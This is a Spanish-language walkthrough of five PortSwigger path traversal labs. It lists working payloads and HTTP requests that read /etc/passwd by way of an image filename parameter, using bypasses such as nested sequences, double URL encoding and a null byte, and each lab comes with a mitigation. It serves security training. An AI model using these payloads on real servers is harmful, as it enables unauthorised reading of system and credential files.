# PortSwigger Web Security Academy: Path Traversal

> **Autor:** MonkeyD4200
> **Herramientas:** Burp Suite (Proxy, HTTP history, Repeater), Firefox + FoxyProxy
> **Entorno:** Kali Linux (VirtualBox)
> **Laboratorios resueltos:** 5

---

## ¿Qué es Path Traversal?

Path Traversal (o Directory Traversal) permite leer archivos arbitrarios del servidor manipulando una ruta que la aplicación usa para cargar recursos. Se logra con secuencias como `../` para salir del directorio previsto.

En todos los laboratorios el objetivo es el mismo: **leer el archivo `/etc/passwd`**.

**Punto de entrada común:** la funcionalidad que carga imágenes de productos.

```
GET /image?filename=51.jpg
```

**Flujo de trabajo general:**
1. Navegar el sitio con el proxy de Burp activo.
2. Localizar en **HTTP history** la petición `GET /image?filename=...`.
3. Enviarla a **Repeater** (`Ctrl + R`).
4. Modificar el parámetro `filename` con el payload de cada laboratorio.
5. Confirmar que la respuesta contiene el contenido de `/etc/passwd`.

---

## Lab 1: File path traversal, simple case

**Nivel:** Apprentice

### Descripción
La aplicación carga imágenes desde una ruta y no aplica ninguna defensa contra secuencias de recorrido de directorios.

### Payload
```
../../../etc/passwd
```

### Petición
```http
GET /image?filename=../../../etc/passwd HTTP/2
Host: <ID-DEL-LAB>.web-security-academy.net
```

### Pasos
1. Interceptar la carga de una imagen y enviarla a Repeater.
2. Reemplazar `51.jpg` por `../../../etc/passwd`.
3. Enviar la petición.

### Resultado
El servidor devuelve el contenido de `/etc/passwd` (usuarios `root`, `peter`, `carlos`, etc.).

![captura](capturas/path-traversal-lab1.png)

### Mitigación
Evitar pasar input del usuario a las APIs del sistema de archivos. Si es necesario, validar con una lista de valores permitidos o canonicalizar la ruta y verificar que empiece por el directorio base.

---

## Lab 2: Traversal sequences blocked with absolute path bypass

**Nivel:** Practitioner

### Descripción
La aplicación bloquea las secuencias `../`, pero acepta rutas absolutas. Esto permite ignorar por completo el directorio base.

### Payload
```
/etc/passwd
```

### Petición
```http
GET /image?filename=/etc/passwd HTTP/2
Host: <ID-DEL-LAB>.web-security-academy.net
```

### Pasos
1. Probar `../../../etc/passwd` y comprobar que es bloqueado.
2. Probar la ruta absoluta `/etc/passwd`.
3. Verificar que el contenido del archivo aparece en la respuesta.

### Resultado
Se lee `/etc/passwd` sin usar ninguna secuencia `../`.

![captura](capturas/path-traversal-lab2.png)

### Mitigación
Bloquear `../` no es suficiente. Hay que rechazar rutas absolutas y validar la ruta final ya resuelta.

---

## Lab 3: Traversal sequences stripped non-recursively

**Nivel:** Practitioner

### Descripción
La aplicación elimina `../` del input, pero **solo una vez** (sin recursión). Si la cadena resultante vuelve a formar `../`, el filtro queda burlado.

### Payload
```
....//....//....//etc/passwd
```

### Cómo funciona
Al quitar el `../` del medio de `....//`, lo que queda es otra vez `../`:

```
....//  →  (se elimina "../")  →  ../
```

### Petición
```http
GET /image?filename=....//....//....//etc/passwd HTTP/2
Host: <ID-DEL-LAB>.web-security-academy.net
```

### Pasos
1. Comprobar que `../../../etc/passwd` no funciona (el filtro lo elimina).
2. Enviar el payload anidado `....//....//....//etc/passwd`.
3. Confirmar la lectura del archivo.

### Resultado
El filtro elimina una vez la secuencia y deja intactas las que reconstruyen el recorrido.

![captura](capturas/path-traversal-lab3.png)

### Mitigación
No depender de sanitizar cadenas con reemplazos. Canonicalizar la ruta y validar el resultado final contra el directorio permitido.

---

## Lab 4: Traversal sequences stripped with superfluous URL-decode

**Nivel:** Practitioner

### Descripción
La aplicación bloquea `../` incluso codificado una vez (`..%2f`), pero decodifica el input una segunda vez después de validarlo. Con **doble codificación URL** se evade el filtro.

### Payload
```
..%252f..%252f..%252fetc/passwd
```

### Cómo funciona
```
/  →  %2f  →  %252f
```
- El filtro ve `%252f` y no lo reconoce como `/`.
- Después, el servidor decodifica una vez más y obtiene `%2f` → `/`.

### Petición
```http
GET /image?filename=..%252f..%252f..%252fetc/passwd HTTP/2
Host: <ID-DEL-LAB>.web-security-academy.net
```

### Pasos
1. Probar `..%2f..%2f..%2fetc/passwd` (bloqueado).
2. Aplicar doble codificación con `%252f`.
3. Verificar el contenido de `/etc/passwd`.

### Resultado
Lectura exitosa del archivo evadiendo la validación.

![captura](capturas/path-traversal-lab4.png)

### Mitigación
Decodificar el input **antes** de validarlo y una sola vez. Validar siempre sobre la ruta final.

---

## Lab 5: Validation of file extension with null byte bypass

**Nivel:** Practitioner

### Descripción
La aplicación exige que el nombre de archivo termine en una extensión válida (por ejemplo `.png`). El byte nulo `%00` corta la cadena en el sistema de archivos, pero la validación lo ignora.

### Payload
```
../../../etc/passwd%00.png
```

### Cómo funciona
- **Validación:** ve que la cadena termina en `.png` y la acepta.
- **Sistema de archivos:** se detiene en `%00` y abre `../../../etc/passwd`.

### Petición
```http
GET /image?filename=../../../etc/passwd%00.png HTTP/2
Host: <ID-DEL-LAB>.web-security-academy.net
```

### Pasos
1. Comprobar que sin extensión el servidor rechaza la petición.
2. Agregar `%00.png` al final del payload.
3. Confirmar el contenido del archivo.

### Resultado
Se lee `/etc/passwd` pasando la validación de extensión.

![captura](capturas/path-traversal-lab5.png)

### Mitigación
Usar versiones actuales del lenguaje que rechacen bytes nulos y validar con listas de valores permitidos, no con extensiones.

---

## Resumen

| # | Laboratorio | Técnica | Payload |
|---|-------------|---------|---------|
| 1 | Simple case | Secuencias `../` directas | `../../../etc/passwd` |
| 2 | Absolute path bypass | Ruta absoluta | `/etc/passwd` |
| 3 | Stripped non-recursively | Anidado | `....//....//....//etc/passwd` |
| 4 | Superfluous URL-decode | Doble codificación URL | `..%252f..%252f..%252fetc/passwd` |
| 5 | Null byte bypass | Byte nulo | `../../../etc/passwd%00.png` |

## Aprendizajes

- Los filtros basados en reemplazo de cadenas casi siempre se pueden evadir.
- El orden entre decodificar y validar importa mucho.
- La defensa correcta es **canonicalizar la ruta y comprobar que queda dentro del directorio base**.

## Referencias

- [PortSwigger: Path Traversal](https://portswigger.net/web-security/file-path-traversal)
- [OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
